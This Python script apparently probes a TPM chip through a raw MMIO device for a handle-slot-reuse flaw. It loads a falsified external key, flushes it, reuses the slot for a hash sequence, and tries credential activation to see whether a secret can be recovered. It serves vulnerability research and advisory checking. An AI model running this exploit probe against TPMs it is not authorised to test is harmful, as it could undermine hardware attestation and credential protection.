#!/usr/bin/env python3
"""B11 v4: empty-Name discriminators + slot-0 variant (TIS loc0 FIFO).

Phase A (mirror v3): EK+A K loaded, falsified external at slot 2, flush,
HashSequenceStart reuses slot 2. Probes on the seq handle:
  ATTACK  blob(fname) + AC(ak_name=fname)     -> BAD_AUTH if name cleared
  C3p     blob(empty) + AC(ak_name=empty)     -> SUCCESS iff seq Name=Empty
  PROBE   blob(fname) + AC(ak_name=empty)     -> INTEGRITY iff auth w/ empty
Phase B (advisory-literal slot 0): falsified loaded FIRST (slot 0), flush,
HashSequenceStart(slot 0), then EK created; same three probes.

Sim (libtpms 0.9.2) signature for patched: ATTACK=BAD_AUTH, C3p=SUCCESS,
PROBE=INTEGRITY. Vulnerable signature: ATTACK=SUCCESS+secret.

Helpers imported from b11_slotreuse.py (v3). Baselines checked after phases.
"""
import hashlib
import importlib.util
import json
import os
import struct
import sys
import time

REPO = "/home/dclavijo/my_code/npct75x-tpm-reverse-engineering"
sys.path.insert(0, REPO)
spec = importlib.util.spec_from_file_location(
    "b11", os.path.join(REPO, "tools/b11_slotreuse.py"))
b11 = importlib.util.module_from_spec(spec)
spec.loader.exec_module(b11)
a6 = b11.a6
from tpm_re.wire import build, tpm2b, u16, u32  # noqa: E402

log = b11.log
rc_str = b11.rc_str
rc_of = b11.rc_of
Tis = b11.Tis
CC_LOAD_EXTERNAL = b11.CC_LOAD_EXTERNAL
HT_TRANSIENT = b11.HT_TRANSIENT

OUT = {}


def make_fpub():
    from cryptography.hazmat.primitives.asymmetric import rsa
    fkey = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    n_bytes = fkey.public_key().public_numbers().n.to_bytes(256, "big")
    fpub = (u16(0x0001) + u16(0x000B) + u32(0x00000420) + tpm2b(b"")
            + u16(0x0010) + u16(0x0010)
            + u16(2048) + u32(0) + tpm2b(n_bytes))
    return fpub, a6.name_of(fpub), hashlib.sha256(n_bytes).hexdigest()


def probes(tis, seq, ek, ek_name, fname, phase):
    res = {}
    # ATTACK: blob(fname) + AC(fname)
    credA = os.urandom(32)
    _st, r = tis.send(a6.cmd_makecred(ek, credA, fname))
    blobA, secretA = a6.parse_makecred(r)
    log(f"[{phase} attack makecred] rc={rc_str(r)} "
        f"blob={None if blobA is None else len(blobA)}B")
    if blobA is not None:
        rc, got = b11.ac_attempt(tis, seq, ek, fname, ek_name, blobA, secretA,
                                 f"{phase} ATTACK(fname)", credA)
        res["attack"] = {"rc": None if rc is None else hex(rc),
                         "match": got == credA}
        # PROBE: blob(fname) + AC(empty auth)
        rc2, got2 = b11.ac_attempt(tis, seq, ek, b"", ek_name, blobA, secretA,
                                   f"{phase} PROBE(empty-auth)", credA)
        res["probe"] = {"rc": None if rc2 is None else hex(rc2),
                        "match": got2 == credA}
    # C3': blob(empty) + AC(empty)
    credC = os.urandom(32)
    _st, r = tis.send(a6.cmd_makecred(ek, credC, b""))
    blobC, secretC = a6.parse_makecred(r)
    log(f"[{phase} C3p makecred] rc={rc_str(r)} "
        f"blob={None if blobC is None else len(blobC)}B")
    if blobC is not None:
        rc3, got3 = b11.ac_attempt(tis, seq, ek, b"", ek_name, blobC, secretC,
                                   f"{phase} C3p(empty)", credC)
        res["c3p"] = {"rc": None if rc3 is None else hex(rc3),
                      "match": got3 == credC}
    return res


def baselines(tis, tag):
    for cc, nm in ((0x20000213, "213"), (0x20000204, "204"), (0x20000216, "216")):
        _st, r = tis.send(build(cc, b""))
        log(f"  baseline[{tag}] {nm}: rc={rc_str(r)} "
            f"resp={None if r is None else r.hex()}")


def main():
    fd = os.open("/dev/tpmmmio", os.O_RDWR)
    tis = Tis(fd)
    intf = struct.unpack("<I", os.pread(fd, 4, 0x30))[0]
    sel, lock, crb = a6.iface(intf)
    log(f"INTF_ID={intf:#010x} selector={sel} lock={lock} crb={crb}")
    if sel != 0:
        log("FATAL: not TIS mode")
        os.close(fd)
        return 1
    b11.drain(tis, "start")

    fpub, fname, nsha = make_fpub()
    log(f"falsified Name={fname.hex()} modulus_sha256={nsha}")

    # ---------------- Phase A: EK+AK first (falsified lands slot 2) -------
    ek, ek_pub = b11.create_primary(tis, a6.ENDORSEMENT, a6.PUB_EK, "A create-ek")
    ak, ak_pub = b11.create_primary(tis, a6.ENDORSEMENT, a6.PUB_AK, "A create-ak")
    if ek is None:
        log("FATAL: EK creation failed (phase A)")
        b11.drain(tis, "a-fatal")
        os.close(fd)
        return 1
    ek_name = a6.name_of(ek_pub)
    log(f"A EK={ek:#x} AK={None if ak is None else hex(ak)}")

    _st, r = tis.send(build(CC_LOAD_EXTERNAL,
                            tpm2b(b"") + tpm2b(fpub) + u32(a6.OWNER)))
    slotA = b11.first_handle(r) if rc_of(r) == 0 else None
    log(f"[A loadexternal] rc={rc_str(r)} handle="
        f"{None if slotA is None else hex(slotA)}")
    OUT["phaseA_slot"] = None if slotA is None else hex(slotA)
    if slotA is not None:
        tis.send(a6.cmd_flush(slotA))
        seqA, framingA = b11.hashseq_start(tis)
        log(f"  transient now: {[hex(h) for h in b11.census(tis, HT_TRANSIENT)]}")
        OUT["phaseA_seq"] = {"handle": None if seqA is None else hex(seqA),
                             "framing": framingA,
                             "reuses_slot": seqA == slotA}
        if seqA is not None:
            OUT["phaseA_probes"] = probes(tis, seqA, ek, ek_name, fname, "A")
        for h in (seqA, ek, ak):
            if h is not None:
                tis.send(a6.cmd_flush(h))
    b11.drain(tis, "phaseA-done")
    baselines(tis, "A")

    # ---------------- Phase B: falsified FIRST (slot 0) -------------------
    _st, r = tis.send(build(CC_LOAD_EXTERNAL,
                            tpm2b(b"") + tpm2b(fpub) + u32(a6.OWNER)))
    slotB = b11.first_handle(r) if rc_of(r) == 0 else None
    log(f"[B loadexternal] rc={rc_str(r)} handle="
        f"{None if slotB is None else hex(slotB)}")
    OUT["phaseB_slot"] = None if slotB is None else hex(slotB)
    if slotB is not None:
        tis.send(a6.cmd_flush(slotB))
        seqB, framingB = b11.hashseq_start(tis)
        log(f"  transient now: {[hex(h) for h in b11.census(tis, HT_TRANSIENT)]}")
        OUT["phaseB_seq"] = {"handle": None if seqB is None else hex(seqB),
                             "framing": framingB,
                             "reuses_slot": seqB == slotB}
        ek2, ek2_pub = b11.create_primary(tis, a6.ENDORSEMENT, a6.PUB_EK,
                                          "B create-ek")
        if ek2 is not None and seqB is not None:
            ek2_name = a6.name_of(ek2_pub)
            OUT["phaseB_probes"] = probes(tis, seqB, ek2, ek2_name, fname, "B")
        for h in (ek2, seqB):
            if h is not None:
                tis.send(a6.cmd_flush(h))
    b11.drain(tis, "phaseB-done")
    baselines(tis, "B")

    with open("/tmp/opencode/b11_v4.json", "w") as f:
        json.dump(OUT, f, indent=1)
    log("== v4 DONE ==")
    os.close(fd)
    return 0


if __name__ == "__main__":
    sys.exit(main())
